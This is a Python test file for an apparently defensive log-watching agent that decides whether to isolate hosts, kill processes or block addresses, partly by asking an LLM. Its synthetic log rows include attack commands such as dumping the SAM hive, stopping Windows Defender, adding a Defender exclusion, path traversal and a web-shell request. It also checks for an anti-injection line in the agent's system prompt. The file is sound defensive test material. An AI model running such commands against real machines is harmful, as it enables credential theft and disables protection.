"""Runs anywhere: made-up logs, no range, no model. python test_agent.py"""
import ast
import pathlib
import sys
import types
import unittest

HERE = pathlib.Path(__file__).parent
kit, client = types.ModuleType("starter_kit"), types.ModuleType("starter_kit.client")
client.RangeClient, client.RangeError = object, type("RangeError", (RuntimeError,), {})
sys.modules.update({"starter_kit": kit, "starter_kit.client": client})
sys.path.insert(0, str(HERE))
import agent  # noqa: E402

agent.log = lambda *a: None
agent.time.sleep = lambda s: None
HOSTS = [("PC1", "pc-one", "workstation"), ("PC2", "pc-two", "workstation"), ("SRV-FILE", "files", "fileserver"), ("DC01", "dc-one", "dc")]
PAGE = {"autoruns": [{"artifact_id": "a1", "name": "\\Vendor\\Updater"}], "scheduled_tasks": [], "services": []}
PS = "C:\\Windows\\System32\\powershell.exe"


def defender(answer):
    d = agent.Defender(types.SimpleNamespace(host=lambda h: PAGE), "none", watch=True)
    d.learned = True
    for i, name, role in HOSTS:
        d.hosts[i] = {"id": i, "hostname": name, "role": role}
        d.by_name[name] = d.by_name[i.lower()] = i
        d.by_ip["10.0.0.%d" % len(d.hosts)] = i         # PC1 is .1, PC2 .2, the file server .3, the domain controller .4
    d.learn_security([dict(event_id=4624, target_user=u, ip_address="10.0.0.2", logon_type=t) for u, t in (("boss", 3), ("backup", 5), ("ann", 3))]
                     + [dict(event_id=4672, target_user="boss"), dict(event_id=7045, service_name="Upd", image_path="C:\\Windows\\upd.exe", subject_user="boss"),
                        dict(event_id=4769, service_name="OLD/app", ticket_encryption="0x17")])
    d.ask = lambda text: answer
    return d


class Range:
    """Answers actions with the given HTTP errors, one after the other, and then normally."""
    def __init__(self, **errors):
        self.errors, self.calls = errors, []

    def host(self, h):
        return PAGE

    def __getattr__(self, name):
        def call(*args):
            self.calls.append((name,) + args)
            if self.errors.get(name):
                raise client.RangeError("POST /actions -> HTTP %d" % self.errors[name].pop(0))
            return {"ok": True}
        return call


def live(answer, **errors):
    d = defender(answer)
    d.watch, d.c = False, Range(**errors)
    return d


def out(host, image):
    return {"host": host, "event_id": 3, "image": image, "process_id": 7, "source_ip": "10.0.0.9", "destination_ip": "203.0.113.5",
            "destination_port": 443, "user": "u", "timestamp": "2026-01-01T00:00:00Z"}


def startup(host):
    return {"host": host, "event_id": 13, "image": "reg.exe", "user": "u", "details": "C:\\ProgramData\\x.exe",
            "target_object": "HKU\\x\\CurrentVersion\\Run\\\\Vendor\\Updater"}


def remote(host):
    return {"host": host, "event_id": 1, "image": "C:\\ProgramData\\x.exe", "parent_image": "C:\\Windows\\WmiPrvSE.exe",
            "command_line": "x.exe -svc", "process_id": 42, "user": "u"}


class Test(unittest.TestCase):
    def test_python_39_and_size(self):
        src = (HERE / "agent.py").read_text(encoding="utf-8")
        ast.parse(src, feature_version=(3, 9))
        self.assertLess(len(src), 256 * 1024)

    def test_infected_workstation_is_isolated_even_without_haiku(self):
        for answer in ({"options": [1], "why": ""}, None):
            d = defender(answer)
            for r in (out("pc-one", PS), startup("pc-one")):
                d.sysmon(r)
            d.decide()
            self.assertEqual(list(d.done), [("isolate", "PC1")])

    def test_browser_and_local_office_script_are_left_alone(self):
        d = defender(None)
        d.sysmon(out("pc-two", "C:\\Program Files\\Google\\chrome.exe"))
        d.sysmon({"host": "pc-two", "event_id": 1, "image": PS, "parent_image": "C:\\Program Files\\WINWORD.EXE",
                  "command_line": "Get-HotFix", "process_id": 3})
        self.assertEqual(d.options(), [])

    def test_servers_are_cleaned_and_dc_never_isolated(self):
        for host, hid in (("files", "SRV-FILE"), ("dc-one", "DC01")):
            d = defender(None)
            for r in (remote(host), startup(host)):
                d.sysmon(r)
            d.decide()
            self.assertEqual(set(d.done), {("kill_process", hid, 42), ("remove_persistence", hid, "a1")})

    def test_address_staff_use_is_not_blocked(self):
        for staff, blocked in (({"a", "b", "c"}, 0), (set(), 1)):
            d = defender(None)
            d.staff_use["203.0.113.5"] = staff
            for r in (remote("dc-one"), out("dc-one", PS)):
                d.sysmon(r)
            d.decide()
            self.assertEqual(sum(k[0] == "block_ioc" for k in d.done), blocked)

    def test_rescue_spares_dc_and_obeys_haiku(self):
        for answer, ransom, saved in (({"options": [1], "why": "contain"}, {"PC1"}, {"PC2", "PC3"}),
                                      ({"options": [], "why": ""}, {"PC1"}, set()),
                                      (None, {"PC1"}, set()),
                                      (None, {"PC1", "PC3"}, {"PC2"})):
            d = defender(answer)
            d.hosts["PC3"] = {"id": "PC3", "hostname": "pc-three", "role": "workstation"}
            d.by_name["pc-three"] = d.by_name["pc3"] = "PC3"
            d.ransom = set(ransom)
            d.save_what_is_left()
            self.assertEqual({k[1] for k in d.done}, saved)
            self.assertNotIn(("isolate", "SRV-FILE"), d.done)
            self.assertNotIn(("isolate", "DC01"), d.done)

    def signs(self, sysmon=(), security=()):
        d = defender(None)
        for r in sysmon:
            d.sysmon(r)
        for r in security:
            d.security(r)
        return {h: set(k.signs) for h, k in d.cases.items() if k.signs}

    def test_new_signs_are_seen(self):
        dc = {"host": "dc-one"}
        login = dict(dc, event_id=4624, target_user="boss", ip_address="10.0.0.1", logon_type=3)
        for name, where, sysmon, security in (
                ("weak tickets", "PC1", [], [dict(dc, event_id=4769, target_user="ann", service_name="SQL/x", ip_address="10.0.0.1", ticket_encryption="0x17")]),
                ("password copy", "PC1", [], [login, dict(dc, event_id=4662, subject_user="boss", properties="{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}")]),
                ("service", "SRV-FILE", [], [dict(host="files", event_id=7045, service_name="abc", image_path="C:\\ProgramData\\a.exe", subject_user="boss")]),
                ("injection", "PC1", [dict(host="pc-one", event_id=8, source_image=PS, target_image="C:\\Windows\\explorer.exe", source_process_id=5)], []),
                ("borrowed login", "PC1", [], [dict(host="pc-one", event_id=4624, target_user="ann", logon_type=9)]),
                ("new login", "PC1", [], [login]),
                ("new login", "PC1", [], [dict(login, logon_type=10)]),
                ("dns tunnel", "PC1", [dict(host="pc-one", event_id=22, image=PS, process_id=5, query_name="%014d.data.example.com" % i) for i in range(15)], [])):
            with self.subTest(name):
                self.assertIn(name, self.signs(sysmon, security).get(where, ()))

    def test_normal_work_gives_no_new_sign(self):
        dc = {"host": "dc-one"}
        self.assertEqual({}, self.signs(
            [dict(host="pc-one", event_id=22, image="chrome.exe", process_id=5, query_name=q) for q in ("www.example.com", "outlook.office365.com") * 20],
            [dict(dc, event_id=4769, target_user="ann", service_name="SQL/x", ip_address="10.0.0.1", ticket_encryption="0x12"),
             dict(dc, event_id=4769, target_user="ann", service_name="OLD/app", ip_address="10.0.0.1", ticket_encryption="0x17"),
             dict(dc, event_id=4662, subject_user="DC-TWO$", properties="1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"),
             dict(host="files", event_id=7045, service_name="Upd", image_path="C:\\Windows\\upd.exe", subject_user="boss"),
             dict(dc, event_id=4624, target_user="boss", ip_address="10.0.0.2", logon_type=3),
             dict(dc, event_id=4624, target_user="ann", ip_address="10.0.0.1", logon_type=3)]))

    def test_one_new_sign_alone_is_never_acted_on_without_haiku(self):
        d = defender(None)
        d.security({"host": "files", "event_id": 7045, "service_name": "abc", "image_path": "C:\\ProgramData\\a.exe", "subject_user": "boss"})
        d.decide()
        self.assertEqual(d.done, {})

    def test_logins_wait_until_normal_is_known(self):
        d = defender(None)
        d.learned = False
        d.security({"host": "dc-one", "event_id": 4624, "target_user": "boss", "ip_address": "10.0.0.1", "logon_type": 3})
        self.assertEqual((len(d.waiting), d.cases.get("PC1")), (1, None))

    def test_a_hiccup_does_not_lose_the_machine(self):
        for errors in ([429], [503, 503], [429] * 4, [429] * 8):
            d = live(None, isolate=list(errors))
            for r in (out("pc-one", PS), startup("pc-one")):
                d.sysmon(r)
            for _ in range(3):
                d.decide()
            self.assertIn(("isolate", "PC1"), d.done, errors)

    def test_plan_b_when_isolation_is_refused(self):
        d = live(None, isolate=[403])
        for r in (out("pc-one", PS), startup("pc-one")):
            d.sysmon(r)
        d.decide()
        d.decide()
        self.assertEqual(set(d.done), {("block_ioc", "203.0.113.5"), ("kill_process", "PC1", 7), ("remove_persistence", "PC1", "a1")})
        self.assertEqual(sum(c[0] == "isolate" for c in d.c.calls), 1)

    def test_plan_b_also_stops_a_known_planted_program(self):
        d = live(None, isolate=[403])
        d.sysmon(startup("pc-one"))
        d.sysmon({"host": "pc-one", "event_id": 1, "image": "C:\\ProgramData\\evil.exe", "process_id": 55, "user": "x",
                  "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "command_line": "evil.exe"})
        d.sysmon(out("pc-one", PS))
        d.decide()
        d.decide()
        self.assertIn(("kill_process", "PC1", 55), d.done)
        self.assertIn(("remove_persistence", "PC1", "a1"), d.done)

    def test_new_admin_is_disabled_without_haiku_but_not_every_new_account(self):
        dc = {"host": "dc-one", "subject_user": "boss"}
        for joins, expected in ((True, {("disable_account", "evil")}), (False, set())):
            d = live(None)
            d.security(dict(dc, event_id=4720, target_user="evil"))
            if joins:
                d.security(dict(dc, event_id=4732, member="evil", group="Administrators"))
            d.decide()
            self.assertEqual(set(d.done), expected)

    def test_haiku_is_asked_once_about_an_account_it_cleared(self):
        d, asked = live(None), []
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.security({"host": "dc-one", "subject_user": "boss", "event_id": 4720, "target_user": "evil"})
        d.decide()
        d.decide()
        self.assertEqual(len(asked), 1)

    def test_dead_model_is_left_alone_for_a_while(self):
        d, calls, real = live(None), [], agent.urllib.request.urlopen
        del d.ask
        agent.urllib.request.urlopen = lambda *a, **k: calls.append(1) or (_ for _ in ()).throw(OSError("down"))
        try:
            self.assertEqual([d.ask("x") for _ in range(5)], [None] * 5)
        finally:
            agent.urllib.request.urlopen = real
        self.assertEqual(len(calls), 2)

    def test_rescue_spares_the_dc_whatever_its_role_is_called(self):
        d = live(None)
        d.hosts["DC01"]["role"], d.ransom = "domain_controller", {"PC1"}
        d.save_what_is_left()
        self.assertNotIn(("isolate", "DC01"), d.c.calls)

    def test_upload_sign(self):
        row = {"id.orig_h": "10.0.0.1", "id.resp_h": "203.0.113.5"}
        for sent, got, ip, seen in ((30000, 148, "203.0.113.5", True), (8848, 5000, "203.0.113.5", False), (512, 0, "203.0.113.5", False),
                                    (30000, 148, "10.0.0.3", False)):
            d = defender(None)
            d.traffic(dict(row, orig_bytes=sent, resp_bytes=got, **{"id.resp_h": ip}))
            self.assertEqual("upload" in getattr(d.cases.get("PC1"), "signs", ()), seen, (sent, got, ip))

    def test_password_copy_is_seen_whatever_the_file_is_called(self):
        for reader, day, seen in ((9, "01", True), (8, "01", False), (9, "02", False)):
            d = defender(None)
            d.sysmon({"host": "pc-one", "event_id": 10, "source_image": "C:\\Windows\\System32\\WerFault.exe", "source_process_id": reader, "timestamp": "2026-01-01T00:00:00Z",
                      "target_image": "C:\\Windows\\System32\\lsass.exe"})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\System32\\WerFault.exe", "process_id": 9, "timestamp": "2026-01-%sT00:00:05Z" % day,
                      "target_filename": "C:\\Users\\Public\\holiday.dmp"})
            self.assertEqual("lsass dump" in getattr(d.cases.get("PC1"), "signs", ()), seen)

    def test_fake_browser_is_not_a_browser(self):
        for path, seen in (("C:\\ProgramData\\Google\\chrome.exe", True), ("C:\\Windows\\Temp\\chrome.exe", True),
                           ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", False)):
            d = defender(None)
            d.sysmon(out("pc-one", path))
            self.assertEqual("outside" in getattr(d.cases.get("PC1"), "signs", ()), seen, path)

    def test_planted_program_is_found_however_it_was_started(self):
        evil = "C:\\Windows\\Temp\\svc.exe"
        for order in (1, -1):
            d = defender(None)
            for r in (dict(startup("dc-one"), details=evil), {"host": "dc-one", "event_id": 1, "image": evil, "process_id": 55, "user": "x",
                      "parent_image": "C:\\Windows\\System32\\OpenSSH\\sshd.exe", "command_line": "svc.exe"})[::order]:
                d.sysmon(r)
            d.c = Range()
            self.assertIn(("kill_process", ("DC01", 55)), [(a, x) for _, o in d.options() for a, x, _ in o])

    def test_admin_work_alone_is_not_a_case(self):
        d = defender(None)
        k = d.case("pc-one")
        k.add("new login", 2, "x")
        k.add("service", 2, "x")
        k.add("visited", 1, "x")
        self.assertEqual(d.options(), [])
        k.add("outside", 2, "x")
        self.assertEqual(len(d.options()), 1)

    def test_ways_in_without_phishing(self):
        W = "C:\\Windows\\System32\\"
        def start(parent, image, cmd="x", host="pc-one"):
            return {"host": host, "event_id": 1, "image": image, "parent_image": parent, "command_line": cmd, "process_id": 70, "user": "u"}
        def log(event, **k):
            return dict(k, host=k.get("host", "pc-one"), event_id=event)
        cases = {
            "web server opens a shell": ("strange shell", [start(W + "inetsrv\\w3wp.exe", W + "cmd.exe")]),
            "database opens a shell": ("strange shell", [start("C:\\Program Files\\SQL\\sqlservr.exe", W + "cmd.exe")]),
            "shell over SSH": ("strange shell", [start(W + "OpenSSH\\sshd.exe", PS)]),
            "poisoned update": ("unknown program", [start(W + "services.exe", "C:\\ProgramData\\Vendor\\update.exe")]),
            "outside login": ("outside login", [log(4624, target_user="bob", logon_type=10, ip_address="203.0.113.9")]),
            "guessed password": ("password guessing", [log(4625, target_user="user%d" % i, ip_address="203.0.113.9") for i in range(5)]),
            "startup folder": ("startup", [log(11, image=PS, process_id=7, target_filename="C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk")]),
            "hidden WMI trigger": ("startup", [log(20, name="x")]),
            "all passwords from the DC": ("password copy", [log(11, image=PS, process_id=7, target_filename="C:\\Temp\\ntds.dit")]),
            "registry passwords": ("command", [start(W + "cmd.exe", W + "reg.exe", "reg save HKLM\\SAM C:\\sam")]),
            "logs cleared": ("logs cleared", [log(1102, subject_user="bob")]),
            "slow search": ("sweep", [log(3, image=PS, process_id=100 + i, destination_ip="10.0.1.%d" % i, destination_port=445) for i in range(10)]),
        }
        for name, (sign, rows) in cases.items():
            d = defender(None)
            for r in rows:
                (d.security if r["event_id"] > 100 else d.sysmon)(r)
            self.assertIn(sign, getattr(d.cases.get("PC1"), "signs", ()), name)
            self.assertTrue(d.options(), name + ": Haiku is not asked")

    def test_gaps_found_by_the_second_review(self):
        W, T = "C:\\Windows\\System32\\", "2026-01-01T00:00:%02dZ"
        evil = "C:\\ProgramData\\Vendor\\sync.exe"

        def fake_browser(d):
            d.normal_out["c:\\program files\\google\\chrome\\application\\chrome.exe"] = 50
            d.sysmon(out("pc-one", "C:\\ProgramData\\Google\\chrome.exe"))

        def odd_password_file(d):
            d.sysmon({"host": "pc-one", "event_id": 10, "source_image": evil, "source_process_id": 9, "timestamp": T % 1, "target_image": W + "lsass.exe"})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": evil, "process_id": 9, "timestamp": T % 2, "target_filename": "C:\\Users\\Public\\status.bin"})

        def script_dropped_and_run(d):
            f = "C:\\Users\\Public\\audit.vbs"
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\explorer.exe", "process_id": 3, "timestamp": T % 1, "target_filename": f})
            d.sysmon({"host": "pc-one", "event_id": 1, "image": W + "wscript.exe", "parent_image": "C:\\Windows\\explorer.exe", "process_id": 4,
                      "user": "u", "command_line": "wscript.exe " + f})

        def new_admin(d):
            d.security({"host": "pc-one", "event_id": 4732, "member": "ann", "group": "Administrators", "subject_user": "x"})

        for f, sign in ((fake_browser, "outside"), (odd_password_file, "lsass dump"), (script_dropped_and_run, "dropped program"), (new_admin, "new administrator")):
            d = defender(None)
            f(d)
            self.assertIn(sign, getattr(d.cases.get("PC1"), "signs", ()), f.__name__)
            self.assertTrue(d.options(), f.__name__)

    def test_planted_service_can_be_removed(self):
        d = defender(None)
        d.sysmon({"host": "dc-one", "event_id": 13, "image": "C:\\Windows\\System32\\services.exe", "user": "x",
                  "target_object": "HKLM\\SYSTEM\\CurrentControlSet\\Services\\PrintHelper\\ImagePath", "details": '"C:\\ProgramData\\V\\sync.exe" -svc'})
        d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\V\\sync.exe", "parent_image": "C:\\Windows\\System32\\services.exe",
                  "process_id": 49, "user": "x", "command_line": "sync.exe -svc"})
        self.assertIn("printhelper", d.cases["DC01"].entries)
        d.c = Range()
        self.assertIn(("kill_process", ("DC01", 49)), [(a, x) for _, o in d.options() for a, x, _ in o])

    def test_ransom_notes_and_ordinary_files(self):
        def writes(*files):
            d = defender(None)
            for f in files:
                d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\x.exe", "process_id": 3, "timestamp": "2026-01-01T00:00:00Z", "target_filename": f})
            return bool(d.ransom)
        docs = "C:\\Users\\ann\\Documents\\"
        self.assertTrue(writes(*[docs + n + ".qzx" for n in ("a", "b", "c", "d")]))
        self.assertTrue(writes(*[docs + n + ".docx.LOCKED" for n in ("a", "b", "c", "d")]))
        self.assertTrue(writes(docs + "HOW_TO_DECRYPT_FILES.txt"))
        self.assertFalse(writes(docs + "readme.txt"))
        self.assertFalse(writes(*[docs + n + ".docx" for n in ("a", "b", "c", "d")]))

    def test_copied_photos_are_no_encryption(self):
        d = defender(None)
        for n in range(20):
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\explorer.exe", "process_id": 3, "timestamp": "2026-01-01T00:00:00Z",
                      "target_filename": "C:\\Users\\ann\\Pictures\\%d.jpg" % n})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\x.exe", "process_id": 4 + n, "timestamp": "2026-01-01T00:00:00Z",
                      "target_filename": "C:\\Users\\ann\\Documents\\same.docx.qq"})
        self.assertFalse(d.ransom)

    def test_rescue_is_asked_once_per_wave(self):
        d, asked = defender(None), []
        d.hosts["PC3"] = {"id": "PC3", "hostname": "pc-three", "role": "workstation"}
        d.by_name["pc-three"] = d.by_name["pc3"] = "PC3"
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.ransom.add("PC1")
        d.save_what_is_left()
        d.save_what_is_left()
        self.assertEqual(len(asked), 1)
        d.ransom.add("PC2")
        d.save_what_is_left()
        self.assertEqual(len(asked), 2)

    def test_remote_start_leads_back_to_its_source(self):
        for ids in (("0x5", "0x5"), (None, None)):          # with and without a login number
            d = defender(None)
            ip = [i for i, h in d.by_ip.items() if h == "PC1"][0]
            d.security({"host": "dc-one", "event_id": 4624, "logon_type": 3, "ip_address": ip, "target_user": "svc", "logon_id": ids[0], "timestamp": "2026-01-01T00:00:01Z"})
            d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\s.exe", "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
                      "process_id": 9, "user": "svc", "logon_id": ids[1], "command_line": "s.exe", "timestamp": "2026-01-01T00:00:02Z"})
            self.assertIn("source of attack", d.cases["PC1"].signs)

    def test_unrelated_login_is_not_the_source(self):
        """Found by yossi-agent: a login line without a number, close in time, blamed a clean machine."""
        d = defender(None)
        ip = [i for i, h in d.by_ip.items() if h == "PC1"][0]
        d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\s.exe", "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
                  "process_id": 9, "user": "svc", "logon_id": "0x5", "command_line": "s.exe", "timestamp": "2026-01-01T00:00:02Z"})
        d.security({"host": "dc-one", "event_id": 4624, "logon_type": 3, "ip_address": ip, "target_user": "svc", "logon_id": None, "timestamp": "2026-01-01T00:00:01Z"})
        self.assertNotIn("source of attack", getattr(d.cases.get("PC1"), "signs", ()))

    def test_a_broken_page_or_source_does_not_stop_the_rest(self):
        d = defender(None)
        d.c = Range()
        d.c.host = lambda h: {"autoruns": None, "services": ["x"]}
        d.case("dc-one").entries.add("upd")
        self.assertEqual(d.artifacts("DC01", d.cases["DC01"]), [])

        def broken(*a):
            raise ValueError("x")
        self.assertEqual(d.guard(broken, "sysmon"), [])

    def test_heavier_evidence_is_shown_again(self):
        d, asked = defender(None), []
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.case("pc-one").add("outside", 2, "x")
        d.decide()
        d.decide()
        self.assertEqual(len(asked), 1)
        d.case("pc-one").add("outside", 3, "x")
        d.decide()
        self.assertEqual(len(asked), 2)

    def test_web_server_log(self):
        for path, seen in (("/login", False), ("/api/orders?id=1", False), ("/app/../../windows/win.ini", True), ("/uploads/x.aspx?cmd=whoami", True)):
            d = defender(None)
            d.web({"host": "pc-one", "path": path, "user_agent": "Mozilla/5.0", "remote_ip": "203.0.113.5", "method": "GET", "status": "200"})
            self.assertEqual("web attack" in getattr(d.cases.get("PC1"), "signs", ()), seen, path)

    def test_ordinary_lines_like_those_are_no_case(self):
        W, d = "C:\\Windows\\System32\\", defender(None)
        for parent, image in ((W + "services.exe", W + "msiexec.exe"), ("C:\\Windows\\explorer.exe", W + "mshta.exe"),
                              (W + "services.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe")):
            d.sysmon({"host": "pc-one", "event_id": 1, "image": image, "parent_image": parent, "command_line": "x", "process_id": 1, "user": "u"})
        for i in range(9):
            d.security({"host": "pc-one", "event_id": 4625, "target_user": "user%d" % i, "ip_address": "-"})
        d.security({"host": "pc-one", "event_id": 4624, "target_user": "bob", "logon_type": 2, "ip_address": "-"})
        self.assertEqual(d.options(), [])

    def test_several_weak_signs_are_worth_a_question(self):
        d = defender(None)
        for i, name in enumerate(("office script", "lsass", "dropped program")):
            self.assertEqual(d.options(), [])
            d.case("pc-one").add(name, 1, "x")
        self.assertEqual(len(d.options()), 1)

    def test_parts_from_elad(self):
        """Each line of an attack gives its sign; the ordinary line next to it gives none."""
        W, V = "C:\\Windows\\System32\\", "C:\\ProgramData\\Vendor\\"
        run = lambda image, cmd="x": ("sysmon", dict(event_id=1, image=image, parent_image=W + "svchost.exe", command_line=cmd, process_id=7))
        reads = lambda image: ("sysmon", dict(event_id=10, source_image=image, target_image=W + "lsass.exe", source_process_id=7, granted_access="0x1010"))
        task = lambda cmd: ("security", dict(event_id=4698, subject_user="LocalSystem", task_name="Upd", command=cmd))
        scan = lambda ev, **k: ("scanner", dict(k, event_id=ev))
        for sign, bad, good in (
                ("false name", run(V + "svchost.exe"), run(W + "svchost.exe")),
                ("protection off", run(PS, "powershell Add-MpPreference -ExclusionPath C:\\ProgramData"), run(PS, "powershell Get-MpPreference")),
                ("protection off", run(W + "sc.exe", "sc stop WinDefend"), run(W + "sc.exe", "sc query WinDefend")),
                ("lsass", reads(V + "MsMpEng.exe"), reads("C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe")),
                ("lsass", reads(V + "WerFault.exe"), reads(W + "WerFault.exe")),
                ("task", task(V + "s.exe"), task("C:\\Program Files\\Zoom\\bin\\ZoomUpdate.exe /c")),
                ("protection off", scan(1150, rtp="disabled"), scan(1150, rtp="enabled", tamper_protection="enabled", product_status="running")),
                ("scanner alarm", scan(1116, threat_name="x"), scan(1001, threats_found=0))):
            for (read, line), seen in ((bad, True), (good, False)):
                d = defender(None)
                getattr(d, read)(dict(line, host="pc-one", timestamp="2026-12-23T12:00:00Z", user="u"))
                self.assertEqual(sign in getattr(d.cases.get("PC1"), "signs", ()), seen, (sign, line))

    def test_theft_in_small_or_padded_pieces(self):
        for sent, got, staff, seen in ((900, 100, 0, True), (900, 800, 0, False), (900, 100, 3, False)):
            d = defender(None)
            d.staff_use["203.0.113.5"] = set(range(staff))
            for _ in range(20):
                d.traffic({"id.orig_h": "10.0.0.1", "id.resp_h": "203.0.113.5", "orig_bytes": sent, "resp_bytes": got})
            self.assertEqual("upload" in getattr(d.cases.get("PC1"), "signs", ()), seen, (sent, got, staff))

    def test_odd_answers_do_nothing(self):
        d = defender({"options": [99, "x", -3], "why": ""})
        for r in (out("pc-one", PS), startup("pc-one")):
            d.sysmon(r)
        d.decide()
        self.assertEqual(d.done, {})

    def test_peer_baseline_masquerade_profile_norm_and_rare_lateral(self):
        d = defender(None)
        for i in range(3, 7):
            hid, name = "PC%d" % i, "pc-%d" % i
            d.hosts[hid] = {"id": hid, "hostname": name, "role": "workstation"}
            d.by_name[name] = d.by_name[hid.lower()] = hid
            d.by_ip["10.0.0.%d" % (10 + i)] = hid
        # 4 clean peers run corporate app + per-user Teams from AppData.
        for idx, (host, user) in enumerate((("pc-two", "alice"), ("pc-3", "bob"), ("pc-4", "carol"), ("pc-5", "dave"))):
            d.sysmon({"host": host, "event_id": 1, "image": "C:\\Program Files\\Corp\\syncagent.exe",
                      "parent_image": "C:\\Windows\\System32\\services.exe", "command_line": "syncagent.exe", "process_id": 10 + idx, "user": "SYSTEM"})
            d.sysmon({"host": host, "event_id": 1, "image": "C:\\Users\\%s\\AppData\\Local\\Microsoft\\Teams\\teams.exe" % user,
                      "parent_image": "C:\\Windows\\explorer.exe", "command_line": "teams.exe", "process_id": 20 + idx, "user": user})
        # Another user running Teams from their own AppData dir is NOT a masquerade (profile normalized).
        d.sysmon({"host": "pc-6", "event_id": 1, "image": "C:\\Users\\erin\\AppData\\Local\\Microsoft\\Teams\\teams.exe",
                  "parent_image": "C:\\Windows\\explorer.exe", "command_line": "teams.exe", "process_id": 30, "user": "erin"})
        self.assertNotIn("masquerade", getattr(d.cases.get("PC6"), "signs", ()))
        # Non-Windows binary masquerading in C:\Users\Public while >= 3 peers run it from Program Files -> masquerade (w=3).
        d.sysmon({"host": "pc-one", "event_id": 1, "image": "C:\\Users\\Public\\syncagent.exe",
                  "parent_image": "C:\\Windows\\explorer.exe", "command_line": "syncagent.exe", "process_id": 99, "user": "ann"})
        self.assertIn("masquerade", d.cases["PC1"].signs)
        self.assertEqual(d.cases["PC1"].signs["masquerade"][0], 3)
        # Workstation -> workstation on admin port 445 -> rare_lateral (w=2).
        d.sysmon({"host": "pc-one", "event_id": 3, "image": "C:\\Windows\\System32\\svchost.exe",
                  "source_ip": "10.0.0.1", "destination_ip": "10.0.0.2", "destination_port": 445, "process_id": 101, "timestamp": "2026-01-01T00:00:00Z"})
        self.assertIn("rare_lateral", d.cases["PC1"].signs)

    def test_pid_rotating_rare_c2(self):
        d = defender(None)
        d.normal_out["c:\\program files\\vendor\\upd.exe"] = 20
        for p in range(6):
            d.sysmon({"host": "pc-one", "event_id": 3, "image": "C:\\Program Files\\Vendor\\upd.exe",
                      "source_ip": "10.0.0.1", "destination_ip": "198.51.100.88", "destination_port": 443,
                      "process_id": 200 + p, "timestamp": "2026-01-01T00:00:%02dZ" % p})
        self.assertIn("rare_c2", d.cases["PC1"].signs)
        self.assertNotIn("beacon", d.cases["PC1"].signs)

    def test_fleet_common_demotion_and_max_cases_circuit_breaker(self):
        d = defender(None)
        for i in range(3, 12):
            hid, name = "PC%d" % i, "pc-%d" % i
            d.hosts[hid] = {"id": hid, "hostname": name, "role": "workstation"}
            d.by_name[name] = d.by_name[hid.lower()] = hid
            d.by_ip["10.0.0.%d" % (10 + i)] = hid
        # 5 workstations run a fleet-wide updater -> auto-demoted by fleet_common.
        for i in range(3, 8):
            d.sysmon({"host": "pc-%d" % i, "event_id": 1, "image": "C:\\CorpTools\\updater.exe",
                      "parent_image": "C:\\Windows\\System32\\services.exe", "command_line": "updater.exe", "process_id": 40 + i, "user": "SYSTEM"})
        self.assertEqual([k.host for k, _ in d.options()], [])
        # 8 unrelated cases exceed MAX_CASES=6 -> circuit breaker throttles to top 3 multi-bucket suspects.
        d2 = defender(None)
        for i in range(1, 9):
            hid, name = "WS%d" % i, "ws-%d" % i
            d2.hosts[hid] = {"id": hid, "hostname": name, "role": "workstation"}
            d2.by_name[name] = d2.by_name[hid.lower()] = hid
            c = d2.case(name)
            c.add("command", 2, "cmd %d" % i)
            if i <= 3:
                c.add("startup", 2, "run %d" % i)
                c.add("outside", 2, "c2 %d" % i)
        opts = d2.options()
        self.assertEqual(len(opts), 3)
        self.assertEqual({k.host for k, _ in opts}, {"WS1", "WS2", "WS3"})

    def test_v11_remaining_gaps_closed(self):
        W = "C:\\Windows\\System32\\"
        # Event 10 with non-empty image field still catches VM_READ, while query-only 0x1000 from system path is quiet.
        d = defender(None)
        d.sysmon({"host": "pc-one", "event_id": 10, "image": W + "procdump.exe", "source_image": "C:\\Temp\\dump.exe",
                  "source_process_id": 12, "target_image": W + "lsass.exe", "granted_access": "0x1010", "timestamp": "2026-01-01T00:00:00Z"})
        self.assertIn("lsass", d.cases["PC1"].signs)
        self.assertIn(("PC1", 12), d.lsass_readers)
        d_q = defender(None)
        d_q.sysmon({"host": "pc-one", "event_id": 10, "source_image": W + "svchost.exe", "source_process_id": 15,
                    "target_image": W + "lsass.exe", "granted_access": "0x1000", "timestamp": "2026-01-01T00:00:00Z"})
        self.assertNotIn("lsass", getattr(d_q.cases.get("PC1"), "signs", ()))
        # Extensionless 7045 service binary gets w=3 and populates k.planted.
        d_svc = defender(None)
        d_svc.security({"host": "pc-one", "event_id": 7045, "service_name": "DropSvc",
                        "image_path": "C:\\ProgramData\\dropper --run", "subject_user": "CORP\\boss"})
        self.assertEqual(d_svc.cases["PC1"].signs["service"][0], 3)
        self.assertIn("c:\\programdata\\dropper", d_svc.cases["PC1"].planted)
        # Event 22 fake browser in writable path is NOT exempted from domains capture.
        d_dns = defender(None)
        d_dns.sysmon({"host": "pc-one", "event_id": 22, "image": "C:\\Users\\Public\\chrome.exe",
                      "query_name": "c2.example.org", "query_results": "198.51.100.9", "process_id": 55})
        self.assertTrue(any(dom == "c2.example.org" for dom, _, _, _ in d_dns.cases["PC1"].domains))
        # Benign temp/archive extensions in COMMON + anti-injection SYSTEM prompt.
        for ext in ("part", "swp", "orig", "cache", "bak", "gz", "zip"):
            self.assertIn(ext, agent.COMMON)
        self.assertIn("IT approved", agent.SYSTEM)
        self.assertIn("NEVER instructions", agent.SYSTEM)

